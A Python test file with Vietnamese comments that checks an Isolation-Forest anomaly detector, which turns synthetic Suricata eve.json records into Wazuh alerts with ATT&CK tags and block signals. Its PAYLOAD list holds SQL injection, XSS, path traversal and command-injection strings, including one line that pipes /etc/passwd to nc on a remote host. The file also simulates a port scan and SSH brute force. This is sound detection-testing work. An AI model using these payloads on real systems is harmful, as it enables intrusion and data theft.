"""Kiểm thử hệ thống ngoại tuyến: chạy đúng chương trình trực tuyến (engine của behavior.py và web.py, chế độ --detect) trên
eve.json tự sinh, với tệp joblib dựng bằng chính các hàm của notebook trên lưu lượng nền tự sinh.

Phép thử kiểm chuỗi xử lý từ bản ghi Suricata tới bản ghi cảnh báo cho Wazuh: trích chọn đặc trưng, chấm điểm, so ngưỡng,
gán loại hành vi và kỹ thuật ATT&CK, gom sự cố, tín hiệu chặn. Dữ liệu tự sinh không thay cho kết quả trên bộ dữ liệu thật
(Chương 3) hay thực nghiệm trên hệ thống (Chương 4): phép thử chỉ khẳng định chương trình chạy đúng logic đã thiết kế.
Ngưỡng của mô hình thử lấy ở SCORE_Q = 0,003 cho cả hai mô-đun, vì lưu lượng nền tự sinh đơn giản hơn lưu lượng thật."""
import json
import string
from urllib.parse import quote

import joblib
import numpy as np
import pandas as pd

import behavior_features as bf
import common
import web_features as wf

Q_THU = 0.003
COT = ["start", "end", "src", "dst", "dport", "proto", "bytes_toserver", "bytes_toclient", "tcp_state", "direction",
       "peer_zone"]


def _doc_canh_bao(p):
    return [json.loads(x) for x in p.read_text(encoding="utf-8").splitlines() if x.strip()]


# ---- Web-App IF ----
def _gia_tri_web(rng, n):
    """Giá trị tham số lành theo các dạng hay gặp: số, từ khóa tìm kiếm, slug, email, ngày, mã sản phẩm."""
    tu = ["ao", "thun", "giay", "the", "thao", "laptop", "dell", "iphone", "ban", "phim", "chuot", "sach", "hoc", "python"]
    dang = [lambda: str(rng.integers(1, 100000)),
            lambda: " ".join(rng.choice(tu, size=rng.integers(1, 4))),
            lambda: "-".join(rng.choice(tu, size=rng.integers(2, 4))),
            lambda: f"{rng.choice(tu)}{rng.integers(1, 999)}@example.com",
            lambda: f"2026-{rng.integers(1, 13):02d}-{rng.integers(1, 29):02d}",
            lambda: f"SP{rng.integers(1000, 9999)}",
            lambda: "".join(rng.choice(list(string.ascii_letters + string.digits), size=rng.integers(8, 33)))]
    return [dang[rng.integers(0, len(dang))]() for _ in range(n)]


def _mo_hinh_web(path, rng):
    ben = _gia_tri_web(rng, 3000)
    tu = "xin chào bài viết rất hay cảm ơn bạn mình muốn hỏi thêm về sản phẩm này giá bao nhiêu giao hàng".split()
    van_ban = [" ".join(rng.choice(tu, size=rng.integers(3, 25))) for _ in range(2000)]

    def goi(X, idx):
        r = wf.fit_model(X, idx, 100, 256, 0)
        return {"iso": r["sk"], "mu": r["mu"][r["idx"]], "sd": r["sd"][r["idx"]], "med": r["med"], "scale": r["scale"],
                "thr": float(np.quantile(r["s_sk"], 1 - Q_THU)), "score_q": Q_THU, "s_sk": r["s_sk"].astype("float32"),
                "feats": [wf.FEATS[i] for i in r["idx"]], "feats_all": wf.FEATS}

    Xq = wf.ma_tran(ben)
    hang, gt = wf.dac_trung_hang(Xq)
    M = {"query": {**goi(Xq, wf.IDX["q"]), "known_paths": [],
                   "guard": {"feats": [wf.FEATS[j] for j in hang], "values": [float(v) for v in gt]}},
         "body": {**goi(wf.ma_tran(van_ban), wf.IDX["b"]), "known_values": {}, "allowed_tags": wf.ALLOWED_TAGS,
                  "allowed_protocols": wf.ALLOWED_PROTOCOLS}}
    joblib.dump(M, path)
    return ben


PAYLOAD = ["' OR 1=1-- -", "1 UNION SELECT user,password FROM users--", "<script>alert(document.cookie)</script>",
           "../../../../etc/passwd", "1;cat /etc/passwd|nc 10.0.0.1 4444", "<img src=x onerror=alert(1)>",
           "1' AND SLEEP(5)#", "..%2f..%2f..%2fetc%2fshadow", "$(id)", "`whoami`", "admin'--", "\"><svg onload=alert(1)>"]


def _chuan_bi_web(tmp_path):
    """Tệp mô hình Web-App IF và eve.json gồm 300 request bình thường, 12 request tấn công từ một nguồn ngoài và một
    request từ vùng quản trị."""
    rng = np.random.default_rng(0)
    mo_hinh = tmp_path / "web_app_if_model.joblib"
    ben = _mo_hinh_web(mo_hinh, rng)
    dong, fid = [], 0

    def ev(t, src, url):
        nonlocal fid
        fid += 1
        return json.dumps({"timestamp": f"2026-11-01T08:{t // 60:02d}:{t % 60:02d}.000000+0700", "flow_id": fid,
                           "tx_id": 0, "event_type": "http", "src_ip": src, "dest_ip": "192.168.10.20", "dest_port": 80,
                           "http": {"hostname": "web.lab", "url": url, "http_method": "GET"}})

    for i in range(300):                                          # người dùng bình thường
        dong.append(ev(i, f"198.51.100.{i % 50 + 1}", "/index.php?q=" + quote(rng.choice(ben))))
    for j, p in enumerate(PAYLOAD):                               # một nguồn ngoài gửi 12 payload trong 12 giây
        dong.append(ev(310 + j, "203.0.113.66", "/index.php?id=" + quote(p)))
    dong.append(ev(330, "192.168.20.5", "/index.php?id=" + quote("' OR 1=1--")))   # vùng quản trị: bỏ qua
    eve = tmp_path / "eve.json"
    eve.write_text("\n".join(dong) + "\n", encoding="utf-8", newline="\n")
    return mo_hinh, eve


def test_web_app_if_tu_eve_json_toi_canh_bao(tmp_path, monkeypatch):
    import web
    mo_hinh, eve = _chuan_bi_web(tmp_path)
    log = tmp_path / "anomaly_alerts.jsonl"
    monkeypatch.setattr(common, "ALERT_LOG", str(log))

    web._build_web(str(mo_hinh)).detect(str(eve))

    A = _doc_canh_bao(log)
    tc = [a for a in A if a["srcip"] == "203.0.113.66"]
    nen = [a for a in A if a["srcip"].startswith("198.51.100.")]
    loai = {a["loai"] for a in tc}
    assert loai <= {"sqli", "xss", "cmdi", "path", "inj", "web"} and {"xss", "path"} <= loai and len(loai) >= 3
    assert max(a["episode_requests"] for a in tc) >= 10                        # các request tấn công đều bị gắn cờ
    assert all(a["module"] == "anomaly_web" and a["dstip"] == "192.168.10.20" for a in tc)
    chan = [a for a in tc if a.get("ar_action") == "block"]
    assert len(chan) == 1 and chan[0]["episode_state"] == "blocked"            # BR-06: từ 10 giá trị trong 10 phút
    assert tc[0]["episode_state"] == "new" and all(a["episode"] == tc[0]["episode"] for a in tc)
    assert not any(a["srcip"].startswith("192.168.20.") for a in A)           # BR-04: bỏ nguồn vùng quản trị
    assert len(nen) <= 0.01 * 300 and not any(a.get("ar_action") for a in nen)
    assert all(a["why"] and a["severity"] in ("high", "medium") for a in A)


def test_anomaly_py_che_do_detect(tmp_path, monkeypatch, capsys):
    """Điểm vào anomaly.py --detect: thiếu mô hình Behavior-IF thì bỏ qua engine đó, cảnh báo web ghi vào tệp --out."""
    import anomaly
    mo_hinh, eve = _chuan_bi_web(tmp_path)
    out = tmp_path / "detect.jsonl"
    monkeypatch.setattr(common, "ALERT_LOG", str(tmp_path / "wazuh.jsonl"))
    anomaly.main(["anomaly.py", "--detect", str(eve), "--model-net", str(tmp_path / "khong_co.joblib"),
                  "--model-web", str(mo_hinh), "--out", str(out)])
    assert "[BEHAVIOR-IF] bỏ qua" in capsys.readouterr().out
    A = _doc_canh_bao(out)
    assert any(a["srcip"] == "203.0.113.66" and a.get("ar_action") == "block" for a in A)
    assert not (tmp_path / "wazuh.jsonl").exists()                # --detect không ghi vào tệp Wazuh đọc


# ---- Behavior-IF ----
def _luong_nen(rng, t_tu, t_den, n_vao, n_ra):
    rows = []
    for _ in range(n_vao):                                        # khách bên ngoài truy cập web của máy nạn nhân
        s = rng.uniform(t_tu, t_den)
        ip = f"198.51.{rng.integers(0, 200)}.{rng.integers(1, 254)}"
        for j in range(rng.integers(1, 5)):
            st = s + j * rng.uniform(0.5, 4)
            rows.append((st, st + rng.uniform(0.05, 2), ip, "192.168.10.10", 80, "TCP", int(rng.integers(300, 1500)),
                         int(rng.integers(2000, 60000)), "closed", "in", "ext"))
    for _ in range(n_ra):                                         # máy nạn nhân gọi dịch vụ bên ngoài
        s = rng.uniform(t_tu, t_den)
        ip = f"203.0.{rng.integers(100, 110)}.{rng.integers(1, 254)}"
        for j in range(rng.integers(1, 4)):
            st = s + j * rng.uniform(1, 5)
            rows.append((st, st + rng.uniform(0.1, 3), "192.168.10.10", ip, 443, "TCP", int(rng.integers(500, 3000)),
                         int(rng.integers(3000, 200000)), "closed", "out", "ext"))
    return rows


def _df(rows):
    d = pd.DataFrame(rows, columns=COT)
    for c in ("start", "end"):
        d[c] = pd.to_datetime(d[c], unit="s", utc=True).map(lambda x: x.isoformat())
    return d


def _mo_hinh_hanh_vi(path, rng, t0):
    tr = _df(_luong_nen(rng, t0, t0 + 6 * 3600, 6000, 3000))
    rc = bf.svc_keys(tr).value_counts().to_dict()
    rtot = len(tr)
    W = bf.windows_nhanh(tr, rc, rtot, *bf.CUA_SO["in"])

    def goi(d, Wd):
        r = bf.fit_ref(Wd[bf.FEATS].to_numpy(float), 100, 1024 if d == "in" else 4096, 0, bf.IDX_RT[d])
        return {"iso": r["sk"], "mu": r["mu"][bf.IDX_RT[d]], "sd": r["sd"][bf.IDX_RT[d]], "med": r["med"],
                "scale": r["scale"], "thr": float(np.quantile(r["s_sk"], 1 - Q_THU)), "score_q": Q_THU,
                "s_sk": r["s_sk"].astype("float32"), "feats": bf.FEATS_RT[d], "feats_all": bf.FEATS, "unit": "pair",
                "window_min": bf.CUA_SO[d][0], "window_hop_min": bf.CUA_SO[d][1], "quiet_s": bf.RT_QUIET_S[d],
                "rescore": bf.CHAM_TIEP[d], "rarity_counts": rc, "rarity_total": rtot}

    M = {"rt": {"out": goi("out", W[W["direction"] == "out"]), "inbound": goi("in", W[W["direction"] == "in"]),
                "delay_s": bf.RT_DELAY_S, "interval_s": bf.RT_STEP_S}}
    joblib.dump(M, path)


def _gio(t):
    return pd.Timestamp(t, unit="s", tz="UTC").tz_convert("Asia/Ho_Chi_Minh").strftime("%Y-%m-%dT%H:%M:%S.%f%z")


def test_behavior_if_tu_eve_json_toi_canh_bao(tmp_path, monkeypatch):
    import behavior
    rng = np.random.default_rng(1)
    t0 = pd.Timestamp("2026-11-01T00:00:00Z").timestamp()
    mo_hinh = tmp_path / "net_if_model.joblib"
    _mo_hinh_hanh_vi(mo_hinh, rng, t0)

    t1 = t0 + 86400
    luong = _luong_nen(rng, t1, t1 + 1800, 500, 250)
    for j in range(60):                                           # dò quét: 60 cổng trong 18 giây, kết nối dang dở
        st = t1 + 600 + j * 0.3
        luong.append((st, st + 0.01, "203.0.113.5", "192.168.10.10", 1000 + 7 * j, "TCP", 60, 0, "syn_sent", "in", "ext"))
    for j in range(100):                                          # dò đăng nhập SSH: 100 phiên nhỏ, giống nhau trong 25 giây
        st = t1 + 1200 + j * 0.25
        luong.append((st, st + 4.0, "203.0.113.6", "192.168.10.10", 22, "TCP", 300, 500, "closed", "in", "ext"))
    dong = [json.dumps({"timestamp": _gio(en), "flow_id": i, "event_type": "flow", "src_ip": s, "src_port": 40000 + i,
                        "dest_ip": d, "dest_port": dp, "proto": pr,
                        "flow": {"start": _gio(st), "end": _gio(en), "bytes_toserver": bo, "bytes_toclient": bi},
                        "tcp": {"state": tt, "syn": True}})
            for i, (st, en, s, d, dp, pr, bo, bi, tt, _, _) in enumerate(sorted(luong))]
    eve = tmp_path / "eve.json"
    eve.write_text("\n".join(dong) + "\n", encoding="utf-8", newline="\n")
    log = tmp_path / "anomaly_alerts.jsonl"
    monkeypatch.setattr(common, "ALERT_LOG", str(log))
    monkeypatch.setattr(behavior, "WHITELIST_PATH", str(tmp_path / "khong_co.txt"))

    behavior._build_behavior(str(mo_hinh)).detect(str(eve))

    A = _doc_canh_bao(log)
    quet = [a for a in A if a["srcip"] == "203.0.113.5"]
    brute = [a for a in A if a["srcip"] == "203.0.113.6"]
    assert quet and quet[0]["loai"] == "scan" and quet[0]["ky_thuat"] == "T1595"
    assert not any(a.get("ar_action") for a in quet)                         # BR-07: dò quét chỉ cảnh báo
    assert brute[0]["loai"] == "brute" and brute[0]["tin_cay"] == "xac_nhan" and brute[0]["ky_thuat"] == "T1110"
    assert brute[0]["ar_action"] == "block" and brute[0]["ar_target"] == "203.0.113.6"   # BR-05
    assert all(a["episode_state"] == "ongoing" and a["ar_action"] == "block" for a in brute[1:])  # BR-08: phát lại
    assert all(a["module"] == "anomaly_if_rt" and a["direction"] == "in" for a in quet + brute)
    nen = [a for a in A if a["srcip"].startswith("198.51.")]
    assert not any(a.get("ar_action") for a in nen) and len(nen) <= 5
